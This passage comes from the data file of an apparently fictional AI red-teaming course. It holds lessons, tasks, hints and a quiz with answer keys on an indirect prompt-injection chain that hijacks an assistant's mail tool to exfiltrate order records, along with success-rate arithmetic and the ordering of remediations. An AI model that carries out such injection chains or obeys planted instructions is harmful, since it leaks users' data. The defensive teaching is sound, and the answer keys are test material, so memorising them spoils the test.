              ["50", "92%", ">99.9%", ">99.9%"],
            ],
          },
          {
            type: "p",
            text: "Read the 5% column once and never let a client call a low ASR 'low risk' again: a technique that succeeds one time in twenty is effectively certain inside fifty free attempts — and attempts against chat products are free, fast and scriptable. The exponent table is also the honest argument FOR monitoring: you cannot make ASR zero, so the compensating control that actually changes the risk curve is attempt-rate limiting and per-source anomaly detection, which bend the k column instead of the ASR column.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "Report the exponent",
            text: "The single most persuasive sentence in an AI report: 'At the measured success rate, an attacker's 20th attempt succeeds with probability 97%.' The exponent is what turns a probability into a certainty a committee can see.",
          },
        ],
        task: {
          prompt: `Your Vela report contains a measured chain: the injection payload runs at ASR 18% (7/40, production pin) and each successful injection yields a full order-record exfiltration via the hijacked mail tool. Attempts are free, unthrottled, and invisible to current monitoring.

The client's risk committee asks: at the measured rate, what is the probability that an attacker achieves at least one success in 10 attempts? Compute 1 − (1 − 0.18)^10 and reply the percentage, rounded to the nearest integer.`,
          format: "an integer percentage with no % sign.",
          example: "if the result of the same formula for ASR 0.5 over 3 attempts is 87.5 you would reply 88",
        },
        answer: {
          type: "input",
          accepted: ["86", "86%", "85", "85.8%"],
          explain:
            "1 − (1 − 0.18)^10 = 1 − 0.82^10. Computing: 0.82^10 ≈ 0.1374, so the at-least-one-success probability ≈ 0.8626 → 86%. Ten free, invisible attempts convert an '18%' finding into an 86% likelihood — and twenty attempts would exceed 97%. This is the exponent argument that moves the finding from 'medium, probabilistic' to 'high, effectively certain under current controls' — and it is why the fix package includes rate limiting and attempt monitoring, not only prompt hardening.",
        },
        hints: [
          "Apply the formula directly: 1 − (1 − 0.18)^10.",
          "Compute 0.82^10 step by step: 0.82² = 0.6724, ^4 = 0.6724² ≈ 0.4521, ^8 ≈ 0.2044, ×0.82² ≈ 0.1374.",
          "1 − 0.1374 ≈ 0.8626 → round to the nearest integer percentage.",
        ],
        guidewalk: [
          "Write the formula: 1 − (1 − ASR)^attempts with ASR = 0.18, attempts = 10.",
          "Compute the complement: 0.82^10 ≈ 0.1374.",
          "Subtract from 1: ≈ 0.8626.",
          "Round to 86 and reply it.",
        ],
        xp: 130,
        minutes: 40,
      },
      {
        id: "AI-206-L4",
        idx: 4,
        title: "Capstone: Delivering the Vela Engagement",
        brief: "Assemble the full report — chain, numbers, and the remediation order that actually gets funded.",
        theory: [
          {
            type: "p",
            text: "The final deliverable of an AI red team engagement is not a list of payloads; it is a decision document. Its spine: the chain narrative (placement → ingestion → action → egress), the numbers attached to each link (ASR, trial counts, exponent arguments), the control map (which architectural fix kills which link), and a remediation order sorted by construction-power — least-privilege tooling and egress allow-lists before prompt hardening, because capability removal survives model updates and prompt rewording does not. Then the residual-risk statement: what remains true after every fix, stated plainly.",
          },
          {
            type: "table",
            head: ["Report section", "Client question it answers"],
            rows: [
              ["executive chain narrative", "what could actually happen to us?"],
              ["per-link evidence + ASR", "prove it, with numbers we can repeat"],
              ["control map (fix → links killed)", "what do we buy first?"],
              ["remediation order (by construction-power)", "what makes it structurally impossible?"],
              ["residual risk statement", "what is still true after we fix everything?"],
            ],
          },
          {
            type: "p",
            text: "The residual statement for the Vela engagement, in the platform's own terms, reads: with least-privilege mail scoping and URL allow-listing deployed, the indirect-injection ASR itself remains nonzero — the model can still be steered — but the chain it feeds is severed at two architectural points, and canary coverage now names any residual leak path within one report cycle. That is the honest end state of AI security: not 'fixed', but 'contained by construction, instrumented for detection, and priced'.",
          },
          {
            type: "table",
            head: ["Remediation tier", "Examples from this engagement", "Fails how?"],
            rows: [
              ["capability removal (by construction)", "least-privilege mail scoping; URL allow-lists", "only if the architecture is rebuilt — survives every model update"],
              ["structural gating", "provenance stripping; confirmation gates on data-derived actions", "if the gate is bypassable under social pressure or volume"],
              ["probabilistic hardening", "prompt rewording; classifier screening", "silently, every time the vendor updates the model or an attacker finds a new shape"],
              ["detection & response", "correlation rules; canaries; attempt-rate alerts", "never prevents — but names the residual and shortens dwell"],
            ],
          },
          {
            type: "p",
            text: "The funded-report test in practice: hand the remediation section to an engineer who has never seen the engagement and ask them what ships first. If they answer 'the mail tool gets scoped to approved domains, because capability removal survives model updates' — the report worked. If they answer 'we should rewrite the prompt' — the report taught the wrong lesson, no matter how good the payloads were.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "The funded report test",
            text: "A report passes when the client's engineering leads can recite the remediation order and the reason for its ordering — construction-power before hardening — without re-reading it. If they can only remember payloads, the report failed.",
          },
        ],
        task: {
          prompt: `Final deliverable check, across the whole AI path. The Vela report's remediation section lists four candidate fixes:

F1 — least-privilege scoping of the send_mail tool to approved domains
F2 — rewriting the system prompt's policy wording to be more emphatic
F3 — URL allow-listing and parameter bounding on all generated links
F4 — provenance stripping + instruction filtering on the READER agent's summaries

Order F1–F4 by CONSTRUCTION POWER — the degree to which each fix eliminates its link by architecture rather than by probability. Reply the four letters in strongest-to-weakest order, joined by hyphens.`,
          format: "four letters joined by single hyphens, strongest first.",
          example: "if the strongest-to-weakest order of four fixes labeled A-D were A, then C, then D, then B, you would reply A-C-D-B",
        },
        answer: {
          type: "input",
          accepted: ["f1-f3-f4-f2"],
          explain:
            "F1 (least-privilege mail scoping) is the strongest by construction: an executor that cannot deliver externally makes the mail-hijack class impossible regardless of model behavior — capability removal. F3 (URL allow-list + parameter bounding) is the same architectural logic applied to the egress channel: the carrier's capacity is removed, not filtered. F4 (provenance stripping + instruction filtering on READER output) is structural but sits at a seam the model still influences — it raises the bar massively yet remains partly probabilistic, because it filters instruction-shaped content rather than removing a capability. F2 (emphatic prompt wording) is pure probability — it survives until the next model update, the next prompt revision, or a payload shaped past its emphasis; it hardens nothing by construction. The funded order: F1, F3, F4, F2 — and F2 ships, but last, labeled honestly as depth, not defense.",
        },
        hints: [
          "Sort by the criterion taught across the path: does the fix REMOVE a capability (architecture), or REDUCE a probability (hardening)?",
          "Two fixes remove capabilities outright — one at the tool executor, one at the egress carrier. One is structural but still content-filtering at a seam. One is wording.",
          "Capability removal at the action executor outranks capability removal at the egress carrier only because the action executor sits earliest in the chain and kills the entire class of mail hijacks. The wording fix is last.",
        ],
        guidewalk: [
          "Classify each fix: capability removal (F1 tool executor, F3 egress carrier), structural filtering (F4 seam), probabilistic hardening (F2 wording).",
          "Order capability removals by chain position and blast radius: F1 kills the whole mail-hijack class; F3 kills the exfil carrier family.",
          "F4 next — structural, but still a filter on model-influenced content.",
          "F2 last — probability only.",
          "Reply the four letters, strongest to weakest, joined by hyphens.",
        ],
        xp: 150,
        minutes: 45,
      },
    ],
    assessment: {
      title: "AI-206 Assessment — AI Red Team Operations",
      questions: [
        {
          q: "'The Vela assistant is in scope' fails as a scope statement because:",
          options: [
            "It names the vendor",
            "It scopes a product, not the channels, tenants, data boundaries, sinks and ceilings that define what may actually be tested",
            "It lacks a date",
            "Assistants cannot be scoped",
          ],
        },
        {
          q: "The two-number rule for probabilistic AI findings requires:",
          options: [
            "Impact and cost",
            "The attack success rate AND the trial count under recorded conditions",
            "CVSS and OWASP IDs",
            "Temperature and top-p",
          ],
        },
        {
          q: "At ASR 0.18 with free unthrottled retries, the probability of at least one success in 20 attempts is approximately:",
          options: ["About 20%", "About 50%", "About 97%", "Exactly 18%"],
        },
        {
          q: "Why does the remediation order put least-privilege tooling before prompt hardening? (choose all that apply)",
          options: [
            "Capability removal eliminates the attack class regardless of model behavior",
            "Prompt hardening is probabilistic and erodes with model updates and prompt revisions",
            "Least privilege is cheaper to implement than prompt edits",
            "Architectural fixes survive the next redeploy",
          ],
          multi: true,
        },
        {
          q: "An honest residual-risk statement after all Vela fixes would say:",
          options: [
            "The system is now fully secure",
            "Injection ASR drops to exactly zero",
            "The chain is severed at architectural points, canaries instrument residual paths, and nonzero steerability remains — contained by construction, not eliminated",
            "No further testing is needed",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "AI scope is channel-shaped: five clauses (channels, tenant/data, extraction, sinks, ceiling) must exist or tests are either unauthorized or untested." },
        { idx: 1, why: "'ASR 18%' without n, temperature and pin is an anecdote; with them it is a reproducible fact." },
        { idx: 2, why: "1 − 0.82^20 ≈ 0.974 — the exponent argument: free retries convert any nonzero ASR into near-certainty." },
        { idxs: [0, 1, 3], why: "Construction-power: capability removal is behavior-independent and durable across updates and redeploys; prompt wording is neither. Cost ordering is not the principle." },
        { idx: 2, why: "AI security's honest end state: contained by construction, instrumented for detection, priced — never 'fixed' in the absolute sense." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
];
